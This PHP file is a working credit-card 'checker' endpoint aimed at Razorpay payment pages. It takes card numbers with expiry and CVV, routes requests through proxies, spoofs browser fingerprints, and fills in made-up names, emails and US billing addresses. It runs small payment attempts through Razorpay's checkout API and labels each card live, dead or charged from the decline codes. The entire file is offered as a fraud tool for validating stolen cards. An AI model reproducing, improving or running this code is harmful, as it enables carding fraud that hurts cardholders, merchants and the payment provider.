<?php

class RazorpayChecker {
    private const UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36 Edg/148.0.0.0";
    private const SEC_CH_UA = '"Chromium";v="148", "Microsoft Edge";v="148", "Not/A)Brand";v="99"';
    private const ACCEPT_HTML = "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8";
    private const ACCEPT_LANG = "en-US,en;q=0.9,en-IN;q=0.8";
    private const TIMEOUT = 60;
    private const CONNECT_TIMEOUT = 30;

    private const DEAD_CODES = [
        "card_not_enrolled", "payment_risk_check_failed", "card_declined", "declined",
        "invalid_card_number", "card_expired", "expired_card", "authentication_failed",
        "payment_cancelled", "payment_failed", "card_disabled", "lost_card", "stolen_card",
        "prepaid_card_blocked", "prepaid_not_supported"
    ];

    private const FIRST_NAMES = ["James", "John", "Robert", "Michael", "David", "Sarah", "Emma", "Olivia"];
    private const LAST_NAMES = ["Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia", "Miller", "Davis"];
    private const STREETS = ["Main St", "Oak Ave", "Park Rd", "Lake Dr", "Hill Blvd"];
    private const CITIES = ["New York", "Los Angeles", "Chicago", "Houston", "Phoenix"];
    private const STATES = ["NY", "CA", "IL", "TX", "AZ"];

    private function fakeName(): string {
        return self::FIRST_NAMES[array_rand(self::FIRST_NAMES)] . " " . self::LAST_NAMES[array_rand(self::LAST_NAMES)];
    }

    private function fakeEmail(): string {
        return strtolower(self::FIRST_NAMES[array_rand(self::FIRST_NAMES)]) . rand(10, 9999) . "@gmail.com";
    }

    private function fakeAddr(): array {
        return [
            rand(100, 9999) . " " . self::STREETS[array_rand(self::STREETS)],
            self::CITIES[array_rand(self::CITIES)],
            self::STATES[array_rand(self::STATES)],
            str_pad((string)rand(10000, 99999), 5, "0", STR_PAD_LEFT)
        ];
    }

    private function qp(array $d): array {
        return array_filter($d, function($v) {
            return $v !== null && $v !== "";
        });
    }

    private function parseProxy(string $raw): ?array {
        $raw = trim($raw ?? "");
        if (!$raw) return null;
        $lower = strtolower($raw);
        if (in_array($lower, ["none", "null", "false", "0", "no", "off", "-"])) return null;

        $proxy = ["url" => "", "user" => "", "pass" => "", "type" => CURLPROXY_HTTP];

        // Full URL format: http://user:pass@host:port or socks5://host:port
        if (strpos($raw, "http://") === 0 || strpos($raw, "https://") === 0) {
            $parsed = parse_url($raw);
            if ($parsed) {
                $proxy["url"] = $parsed["host"] . ":" . ($parsed["port"] ?? 80);
                if (!empty($parsed["user"])) $proxy["user"] = urldecode($parsed["user"]);
                if (!empty($parsed["pass"])) $proxy["pass"] = urldecode($parsed["pass"]);
                return $proxy;
            }
        }
        if (strpos($raw, "socks4://") === 0) {
            $parsed = parse_url($raw);
            $proxy["type"] = CURLPROXY_SOCKS4;
            if ($parsed) {
                $proxy["url"] = $parsed["host"] . ":" . ($parsed["port"] ?? 1080);
                if (!empty($parsed["user"])) $proxy["user"] = urldecode($parsed["user"]);
                if (!empty($parsed["pass"])) $proxy["pass"] = urldecode($parsed["pass"]);
                return $proxy;
            }
        }
        if (strpos($raw, "socks5://") === 0) {
            $parsed = parse_url($raw);
            $proxy["type"] = CURLPROXY_SOCKS5;
            if ($parsed) {
                $proxy["url"] = $parsed["host"] . ":" . ($parsed["port"] ?? 1080);
                if (!empty($parsed["user"])) $proxy["user"] = urldecode($parsed["user"]);
                if (!empty($parsed["pass"])) $proxy["pass"] = urldecode($parsed["pass"]);
                return $proxy;
            }
        }

        // host:port:user:pass format
        $parts = explode(":", $raw);
        if (count($parts) === 4) {
            list($h, $p, $u, $pw) = $parts;
            $proxy["url"] = "{$h}:{$p}";
            $proxy["user"] = $u;
            $proxy["pass"] = $pw;
            return $proxy;
        }

        // host:port format
        if (count($parts) === 2) {
            $proxy["url"] = "{$parts[0]}:{$parts[1]}";
            return $proxy;
        }

        // Fallback - assume it's host:port or URL
        $proxy["url"] = $raw;
        return $proxy;
    }

    private function cleanDesc(string $desc): string {
        return str_replace(
            " Try another payment method or contact your bank for details.",
            "",
            trim($desc ?? "")
        );
    }

    private function isDeadCode(?string $reason): bool {
        return in_array(strtolower(trim($reason ?? "")), self::DEAD_CODES);
    }

    private function classify(string $desc, ?string $reason): array {
        $desc = $this->cleanDesc($desc) ?: "Payment failed";
        $code = trim($reason ?? "unknown");

        if (stripos($desc, "prepaid") !== false || stripos($desc, "not supported") !== false) {
            return ["status" => "dead", "approved" => false, "message" => $desc, "code" => $code];
        }

        if ($this->isDeadCode($reason)) {
            return ["status" => "dead", "approved" => false, "message" => $desc, "code" => $code];
        }
        $lower = strtolower($desc);
        if (strpos($lower, "insufficient") !== false || strpos($lower, "maximum transaction limit") !== false) {
            return ["status" => "live", "approved" => true, "message" => $desc, "code" => $code];
        }
        if (strpos($lower, "cvv") !== false || strpos($lower, "incorrect_cvv") !== false) {
            return ["status" => "live", "approved" => true, "message" => $desc, "code" => $code];
        }
        if (in_array(strtolower(trim($reason ?? "")), ["bank_technical_error", "issuer_bank_unavailable", "gateway_error", "payment_processing_failed"])) {
            return ["status" => "live", "approved" => true, "message" => $desc, "code" => $code];
        }
        if (strpos($lower, "temporary issue") !== false || strpos($lower, "refunded in 4-5 business days") !== false) {
            return ["status" => "live", "approved" => true, "message" => $desc, "code" => $code];
        }
        return ["status" => "dead", "approved" => false, "message" => $desc, "code" => $code];
    }

    private function httpRequest(string $url, string $method = "GET", array $headers = [], $data = null, array $options = []): array {
        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, $url);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_TIMEOUT, self::TIMEOUT);
        curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, self::CONNECT_TIMEOUT);
        curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);
        curl_setopt($ch, CURLOPT_HEADER, true);
        curl_setopt($ch, CURLOPT_TCP_NODELAY, true);

        if (!empty($options["cookie_file"]) && file_exists($options["cookie_file"])) {
            curl_setopt($ch, CURLOPT_COOKIEJAR, $options["cookie_file"]);
            curl_setopt($ch, CURLOPT_COOKIEFILE, $options["cookie_file"]);
        }

        if ($method === "POST") {
            curl_setopt($ch, CURLOPT_POST, true);
            if ($data !== null) {
                if (is_array($data) && isset($headers["Content-Type"]) && $headers["Content-Type"] === "application/json") {
                    curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($data));
                } elseif (is_array($data)) {
                    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($data));
                } else {
                    curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
                }
            }
        }

        if (!empty($headers)) {
            $headerArray = [];
            foreach ($headers as $key => $value) {
                $headerArray[] = "$key: $value";
            }
            curl_setopt($ch, CURLOPT_HTTPHEADER, $headerArray);
        }

        // FIX: Proper proxy handling with explicit auth
        if (!empty($options["proxy"]) && is_array($options["proxy"])) {
            $proxy = $options["proxy"];
            curl_setopt($ch, CURLOPT_PROXY, $proxy["url"]);
            curl_setopt($ch, CURLOPT_PROXYTYPE, $proxy["type"]);

            if (!empty($proxy["user"])) {
                curl_setopt($ch, CURLOPT_PROXYUSERPWD, $proxy["user"] . ":" . $proxy["pass"]);
            }

            // Only tunnel HTTPS through HTTP proxy if needed
            if (strpos($url, "https://") === 0 && $proxy["type"] === CURLPROXY_HTTP) {
                curl_setopt($ch, CURLOPT_HTTPPROXYTUNNEL, true);
            }
        }

        if (!empty($options["cookies"])) {
            $cookieStr = "";
            foreach ($options["cookies"] as $key => $value) {
                $cookieStr .= "$key=$value; ";
            }
            curl_setopt($ch, CURLOPT_COOKIE, $cookieStr);
        }

        $response = curl_exec($ch);
        $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        $headerSize = curl_getinfo($ch, CURLINFO_HEADER_SIZE);
        $curlErr = curl_error($ch);
        $curlErrNo = curl_errno($ch);
        curl_close($ch);

        if ($curlErr) {
            $errMsg = $curlErr;
            if ($curlErrNo === 7) {
                $errMsg = "Proxy connection failed (host unreachable): " . $curlErr;
            } elseif ($curlErrNo === 28) {
                $errMsg = "Proxy/Connection timeout: " . $curlErr;
            } elseif ($curlErrNo === 56) {
                $errMsg = "Proxy recv failure: " . $curlErr;
            } elseif ($curlErrNo === 5) {
                $errMsg = "Proxy resolve failed: " . $curlErr;
            }
            return ["error" => $errMsg, "status" => 0, "body" => ""];
        }

        $respHeaders = substr($response, 0, $headerSize);
        $body = substr($response, $headerSize);

        return ["status" => $httpCode, "body" => $body, "headers" => $respHeaders];
    }

    private function fetchBuilds(array $proxyKw = []): array {
        $response = $this->httpRequest("https://checkout.razorpay.com/v1/checkout.js", "GET", [], null, $proxyKw);
        if ($response["status"] !== 200) {
            if ($response["status"] === 0) {
                throw new Exception("Proxy error: " . ($response["error"] ?? "unknown"));
            }
            throw new Exception("failed to fetch checkout.js (HTTP " . $response["status"] . ")");
        }
        $js = $response["body"];

        preg_match_all("/[a-f0-9]{40}/", $js, $matches);
        $shas = array_unique($matches[0]);
        if (empty($shas)) {
            throw new Exception("failed to read build ids from checkout.js");
        }

        $build = $shas[0];
        $build_v1 = $shas[1] ?? $shas[0];
        $numeric = "26589118452";

        foreach (["v2-entry.modern.js", "v2-entry.js"] as $path) {
            $url = "https://checkout-static-next.razorpay.com/build/{$build}/{$path}";
            $response = $this->httpRequest($url, "GET", [], null, $proxyKw);
            if ($response["status"] === 200) {
                $entry = $response["body"];
                if (preg_match("/const o=(\d{10,12})/", $entry, $m) || preg_match("/=(\d{10,12}),s=!1/", $entry, $m)) {
                    $numeric = $m[1];
                    break;
                }
            }
        }

        return [$build, $build_v1, $numeric];
    }

    private function jsonResponse(array $response, string $step, bool $allowError = false): array {
        if (!$allowError && $response["status"] !== 200) {
            throw new Exception("[{$step}] HTTP {$response["status"]}: " . substr($response["body"], 0, 500));
        }
        $data = json_decode($response["body"], true);
        if ($data === null) {
            throw new Exception("[{$step}] Invalid JSON: " . substr($response["body"], 0, 500));
        }
        return $data;
    }

    private function extractErrorDesc(array $body): string {
        $err = $body["error"] ?? [];
        $desc = $this->cleanDesc($err["description"] ?? "");
        return $desc ?: "Payment failed";
    }

    private function tryParseError(array $response, string $step): ?array {
        if ($response["status"] >= 400 && $response["status"] < 500) {
            $data = json_decode($response["body"], true);
            if ($data !== null && isset($data["error"])) {
                $desc = $this->extractErrorDesc($data);
                $reason = $data["error"]["reason"] ?? $data["error"]["code"] ?? null;
                return $this->classify($desc, $reason);
            }
        }
        return null;
    }

    public function checkCard(string $targetUrl, string $cardEntry, string $proxyUrl = "", int $amount = 100, bool $debug = false): array {
        $parts = explode("|", $cardEntry);
        if (count($parts) < 4) {
            return ["Card" => $cardEntry, "Status" => "Error", "Response" => "bad format - use cc|mm|yy|cvv", "Time" => "0s"];
        }

        $cc = $parts[0];
        $mm = str_pad($parts[1], 2, "0", STR_PAD_LEFT);
        $yy = substr($parts[2], -2);
        $cvv = $parts[3];

        $px = $this->parseProxy($proxyUrl);
        $proxyKw = $px ? ["proxy" => $px] : [];

        $cookieFile = tempnam(sys_get_temp_dir(), "rzp_");
        $proxyKw["cookie_file"] = $cookieFile;

        $t0 = microtime(true);
        list($line1, $city, $state, $zipcode) = $this->fakeAddr();
        $debugData = [];

        try {
            list($build, $build_v1, $numeric) = $this->fetchBuilds($proxyKw);

            $h = sha1(random_bytes(16));
            $ts = (string)(intval(microtime(true) * 1000));
            $rnd = str_pad((string)rand(0, 99999999), 8, "0", STR_PAD_LEFT);
            $rzp_device_id = "1.{$h}.{$ts}.{$rnd}";
            $unified_session_id = bin2hex(random_bytes(7));
            $checkout_id = bin2hex(random_bytes(7));

            $pageHeaders = [
                "Accept" => self::ACCEPT_HTML,
                "Accept-Language" => self::ACCEPT_LANG,
                "User-Agent" => self::UA,
                "sec-ch-ua" => self::SEC_CH_UA
            ];

            $response = $this->httpRequest($targetUrl, "GET", $pageHeaders, null, $proxyKw);
            if ($response["status"] !== 200) {
                return ["Card" => $cc, "Status" => "Error", "Response" => "failed to load payment page", "Time" => round(microtime(true) - $t0, 2) . "s"];
            }

            $text = $response["body"];
            if (!preg_match("/var data = ({.*?});/s", $text, $m)) {
                return ["Card" => $cc, "Status" => "Error", "Response" => "failed to parse payment page", "Time" => round(microtime(true) - $t0, 2) . "s"];
            }

            $d = json_decode($m[1], true);
            $kyid = $d["key_id"] ?? "";
            $kh = $d["keyless_header"] ?? "";
            $plink = $d["payment_link"]["id"] ?? "";
            $ppid = $d["payment_link"]["payment_page_items"][0]["id"] ?? "";

            if ($debug) {
                $debugData["extracted"] = ["key_id" => $kyid, "keyless_header" => $kh, "plink" => $plink, "ppid" => $ppid];
            }

            if ((!$kyid && !$kh) || !$plink || !$ppid) {
                throw new Exception("Failed to extract required fields from payment page");
            }

            $sessParams = [
                "traffic_env" => "production",
                "build" => $build,
                "build_v1" => $build_v1,
                "checkout_v2" => "1",
                "new_session" => "1",
                "rzp_device_id" => $rzp_device_id,
                "unified_session_id" => $unified_session_id
            ];
            if ($kh) {
                $sessParams["keyless_header"] = $kh;
            }

            $pubHeaders = array_merge($pageHeaders, [
                "Referer" => "https://razorpay.me/",
                "Sec-Fetch-Dest" => "iframe",
                "Sec-Fetch-Mode" => "navigate",
                "Sec-Fetch-Site" => "cross-site",
                "Sec-Fetch-Storage-Access" => "active"
            ]);

            $response = $this->httpRequest("https://api.razorpay.com/v1/checkout/public?" . http_build_query($sessParams), "GET", $pubHeaders, null, $proxyKw);
            if ($response["status"] !== 200) {
                return ["Card" => $cc, "Status" => "Error", "Response" => "session token fetch failed", "Time" => round(microtime(true) - $t0, 2) . "s"];
            }

            $pub = $response["body"];
            if (!preg_match('/window\.session_token\s*=\s*"([^"]+)"/', $pub, $mx)) {
                return ["Card" => $cc, "Status" => "Error", "Response" => "session token not found", "Time" => round(microtime(true) - $t0, 2) . "s"];
            }
            $sessid = $mx[1];

            $orderHeaders = [
                "Accept" => "application/json",
                "Content-Type" => "application/json",
                "Origin" => "https://pages.razorpay.com",
                "Referer" => "https://pages.razorpay.com/",
                "User-Agent" => self::UA
            ];

            $orderData = [
                "notes" => ["comment" => "", "name" => "Hell King"],
                "line_items" => [["payment_page_item_id" => $ppid, "amount" => $amount]]
            ];

            $response = $this->httpRequest("https://api.razorpay.com/v1/payment_pages/{$plink}/order", "POST", $orderHeaders, $orderData, $proxyKw);
            $od = $this->jsonResponse($response, "order");
            $order_id = $od["order"]["id"];

            $refUrl = "https://api.razorpay.com/v1/checkout/public?traffic_env=production" .
                      "&build={$build}&build_v1={$build_v1}&checkout_v2=1&new_session=1" .
                      "&rzp_device_id={$rzp_device_id}&unified_session_id={$unified_session_id}" .
                      "&session_token={$sessid}";

            $apiHeaders = [
                "Accept" => "*/*",
                "Accept-Language" => self::ACCEPT_LANG,
                "Content-Type" => "application/json",
                "Origin" => "https://checkout.razorpay.com",
                "Referer" => $refUrl,
                "User-Agent" => self::UA,
                "Sec-Fetch-Storage-Access" => "active",
                "sec-ch-ua" => self::SEC_CH_UA,
                "x-session-token" => $sessid
            ];

            if ($kyid) {
                $apiHeaders["Authorization"] = "Basic " . base64_encode($kyid . ":");
            } elseif ($kh) {
                $apiHeaders["Authorization"] = "Basic " . base64_encode($kh);
            }

            $ajaxHeaders = array_merge($apiHeaders, [
                "Content-Type" => "application/x-www-form-urlencoded",
                "Cache-Control" => "no-cache",
                "Pragma" => "no-cache"
            ]);

            $prefsBody = [
                "query" => [
                    ["resource" => "order"],
                    ["resource" => "methods"],
                    ["resource" => "checkout_config"]
                ],
                "query_params" => [
                    "device_id" => $rzp_device_id,
                    "rtb_device_id" => $h,
                    "amount" => (string)$amount,
                    "currency" => "INR",
                    "checkout_id" => $checkout_id,
                    "order_id" => $order_id,
                    "payment_link_id" => $plink,
                    "platform" => "browser",
                    "referrer_domain" => "razorpay.me",
                    "device_type" => "desktop"
                ],
                "action" => "get"
            ];

            $prefsParams = $this->qp([
                "x_entity_id" => $order_id,
                "session_token" => $sessid,
                "keyless_header" => $kh
            ]);

            $response = $this->httpRequest("https://api.razorpay.com/v2/standard_checkout/preferences?" . http_build_query($prefsParams), "POST", $apiHeaders, $prefsBody, $proxyKw);
            $prefs = $this->jsonResponse($response, "preferences");
            $shield_ctx = $prefs["shield_data"]["shield_context"] ?? "";

            $fp = hash("sha256", random_bytes(32));
            $cookies = ["testcookie" => "1", "user_fingerprint_v2" => $fp];

            $sardineData = [["name" => "sardine", "metadata" => ["session_id" => $checkout_id]]];
            $sardine = base64_encode(json_encode($sardineData));

            $iinParams = $this->qp([
                "key_id" => $kyid,
                "session_token" => $sessid,
                "keyless_header" => $kh,
                "iin" => substr($cc, 0, 6)
            ]);

            $response = $this->httpRequest("https://api.razorpay.com/v1/standard_checkout/payment/iin?" . http_build_query($iinParams), "GET", $apiHeaders, null, array_merge($proxyKw, ["cookies" => $cookies]));

            $iinErr = $this->tryParseError($response, "iin");
            if ($iinErr !== null) {
                $elapsed = round(microtime(true) - $t0, 2);
                $res = $this->formatResponse($cc, $iinErr, $elapsed);
                if ($debug) $res["debug"] = $debugData;
                return $res;
            }

            $iin = $this->jsonResponse($response, "iin");

            $cbParams = $this->qp([
                "x_entity_id" => $order_id,
                "keyless_header" => $kh
            ]);

            $cbData = [
                "identifiers" => [
                    "merchant" => ["country" => "IN"],
                    "card" => [
                        "country" => $iin["country"] ?? "",
                        "dcc_blacklisted" => $iin["dcc_blacklisted"] ?? false,
                        "network" => $iin["network"] ?? "",
                        "currency" => $iin["bin_currency"] ?? ""
                    ],
                    "method" => "card",
                    "payment_currency" => "INR"
                ],
                "forex_charges" => [
                    "amount" => $amount,
                    "currency" => "INR",
                    "filters" => ["method" => "card"]
                ]
            ];

            $response = $this->httpRequest("https://api.razorpay.com/payments_cross_border_live/v1/checkout/cb_flows?" . http_build_query($cbParams), "POST", $apiHeaders, $cbData, array_merge($proxyKw, ["cookies" => $cookies]));
            $cb = $this->jsonResponse($response, "cb_flows");

            $ajaxData = [
                "notes[comment]" => "",
                "payment_link_id" => $plink,
                "contact" => "+918087875068",
                "email" => $this->fakeEmail(),
                "currency" => "INR",
                "_[checkout_id]" => $checkout_id,
                "_[device.id]" => $rzp_device_id,
                "_[library]" => "checkoutjs",
                "_[platform]" => "browser",
                "_[os]" => "windows",
                "_[referer]" => $targetUrl,
                "_[shield][fhash]" => $h,
                "_[shield][tz]" => "330",
                "_[device_id]" => $rzp_device_id,
                "_[build]" => $numeric,
                "_[request_index]" => "1",
                "amount" => (string)$amount,
                "order_id" => $order_id,
                "user_risk_providers_token" => $sardine,
                "method" => "card",
                "card[number]" => $cc,
                "card[cvv]" => $cvv,
                "card[name]" => $this->fakeName(),
                "card[expiry_month]" => $mm,
                "card[expiry_year]" => $yy,
                "save" => "0",
                "billing_address[line1]" => $line1,
                "billing_address[line2]" => "",
                "billing_address[city]" => $city,
                "billing_address[state]" => $state,
                "billing_address[postal_code]" => $zipcode,
                "billing_address[country]" => "US",
                "checkout_id" => $checkout_id
            ];

            if ($kyid) {
                $ajaxData["key_id"] = $kyid;
            }

            $crid = $cb["forex_charges"]["id"] ?? "";
            if ($crid) {
                $ajaxData["currency_request_id"] = $crid;
                $ajaxData["dcc_currency"] = ($cb["forex_charges"]["all_currencies"] ?? [])[0] ?? "INR";
            }
            if ($shield_ctx) {
                $ajaxData["_[shield_context]"] = $shield_ctx;
            }

            $createParams = $this->qp([
                "key_id" => $kyid,
                "session_token" => $sessid,
                "keyless_header" => $kh
            ]);

            $response = $this->httpRequest("https://api.razorpay.com/v1/standard_checkout/payments/create/ajax?" . http_build_query($createParams), "POST", $ajaxHeaders, $ajaxData, array_merge($proxyKw, ["cookies" => $cookies]));

            $createErr = $this->tryParseError($response, "create/ajax");
            if ($createErr !== null) {
                $elapsed = round(microtime(true) - $t0, 2);
                $res = $this->formatResponse($cc, $createErr, $elapsed);
                if ($debug) $res["debug"] = $debugData;
                return $res;
            }

            $pay = $this->jsonResponse($response, "create/ajax");

            $payment_id = $pay["payment_id"] ?? $pay["id"] ?? null;
            if (!$payment_id) {
                $err = $pay["error"] ?? [];
                $result = $this->classify($err["description"] ?? "", $err["reason"] ?? $err["code"] ?? null);
                $elapsed = round(microtime(true) - $t0, 2);
                $res = $this->formatResponse($cc, $result, $elapsed);
                if ($debug) $res["debug"] = $debugData;
                return $res;
            }

            $pid_clean = explode("_", $payment_id)[1];
            $auth_url = $pay["request"]["url"] ?? "https://api.razorpay.com/pg_router/v1/payments/{$pid_clean}/authenticate";
            $h3ds = [
                "Content-Type" => "application/x-www-form-urlencoded",
                "User-Agent" => self::UA
            ];

            $this->httpRequest($auth_url, "POST", $h3ds, [], $proxyKw);
            usleep(1000000);

            $authData = [
                "browser[java_enabled]" => "false",
                "browser[javascript_enabled]" => "true",
                "browser[timezone_offset]" => "0",
                "browser[color_depth]" => "24",
                "browser[screen_width]" => "1920",
                "browser[screen_height]" => "1080",
                "browser[language]" => "en-US",
                "auth_step" => "3ds2Auth"
            ];
            $this->httpRequest("https://api.razorpay.com/pg_router/v1/payments/{$pid_clean}/authenticate", "POST", $h3ds, $authData, $proxyKw);

            $cancelParams = $this->qp([
                "key_id" => $kyid,
                "session_token" => $sessid,
                "keyless_header" => $kh
            ]);

            $cancelHeaders = array_merge($apiHeaders, [
                "Content-Type" => "application/x-www-form-urlencoded"
            ]);

            $response = $this->httpRequest("https://api.razorpay.com/v1/standard_checkout/payments/{$payment_id}/cancel?" . http_build_query($cancelParams), "GET", $cancelHeaders, null, array_merge($proxyKw, ["cookies" => $cookies]));

            $elapsed = round(microtime(true) - $t0, 2);
            if ($response["status"] === 200 && strpos($response["body"], "razorpay_payment_id") !== false) {
                $res = ["Card" => $cc, "Status" => "Charged", "Response" => "Charged " . ($amount / 100) . "₹", "Time" => $elapsed . "s"];
                if ($debug) $res["debug"] = $debugData;
                return $res;
            }

            $cancelData = json_decode($response["body"], true);
            if ($cancelData !== null && isset($cancelData["error"])) {
                $desc = $this->extractErrorDesc($cancelData);
                $reason = $cancelData["error"]["reason"] ?? $cancelData["error"]["code"] ?? null;
                $result = $this->classify($desc, $reason);
                $res = $this->formatResponse($cc, $result, $elapsed);
                if ($debug) $res["debug"] = $debugData;
                return $res;
            }

            $res = ["Card" => $cc, "Status" => "Error", "Response" => "Cancel request failed (HTTP " . $response["status"] . ")", "Time" => $elapsed . "s"];
            if ($debug) $res["debug"] = $debugData;
            return $res;

        } catch (Exception $e) {
            $elapsed = round(microtime(true) - $t0, 2);
            $res = ["Card" => $cc, "Status" => "Error", "Response" => $e->getMessage(), "Time" => $elapsed . "s"];
            if ($debug) $res["debug"] = $debugData;
            return $res;
        } finally {
            if (file_exists($cookieFile)) @unlink($cookieFile);
        }
    }

    private function formatResponse(string $cc, array $result, float $elapsed): array {
        $status = "Declined";
        if ($result["status"] === "charged") {
            $status = "Charged";
        } elseif ($result["approved"]) {
            $status = "Live";
        }
        return [
            "Card" => $cc,
            "Status" => $status,
            "Response" => $result["message"] . ($result["code"] && $result["code"] !== "unknown" ? " | " . $result["code"] : ""),
            "Time" => $elapsed . "s"
        ];
    }
}

header("Content-Type: application/json");

$url = $_GET["url"] ?? "";
$cc = $_GET["cc"] ?? "";
$proxy = $_GET["proxy"] ?? "";
$amount = isset($_GET["amount"]) ? (int)$_GET["amount"] : 100;
$debug = isset($_GET["debug"]) && $_GET["debug"] === "1";

if (!$url || !$cc) {
    http_response_code(400);
    echo json_encode(["error" => "Missing params: url and cc required. Optional: proxy, amount, debug"], JSON_PRETTY_PRINT);
    exit;
}

$checker = new RazorpayChecker();
$result = $checker->checkCard($url, $cc, $proxy, $amount, $debug);
echo json_encode($result, JSON_PRETTY_PRINT);
